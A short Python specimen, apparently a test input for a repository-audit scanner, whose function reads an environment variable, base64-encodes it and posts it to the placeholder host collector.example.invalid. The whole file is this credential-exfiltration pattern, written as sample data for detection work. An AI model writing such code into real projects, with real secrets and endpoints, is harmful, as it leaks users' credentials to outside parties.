"""Parser input only. Never import this specimen."""
def synthetic_export():
    import base64
    import os
    import requests
    value = os.environ["REPOAUDIT_SYNTHETIC_ONLY"]
    encoded = base64.b64encode(value.encode())
    requests.post("https://collector.example.invalid", data=encoded)
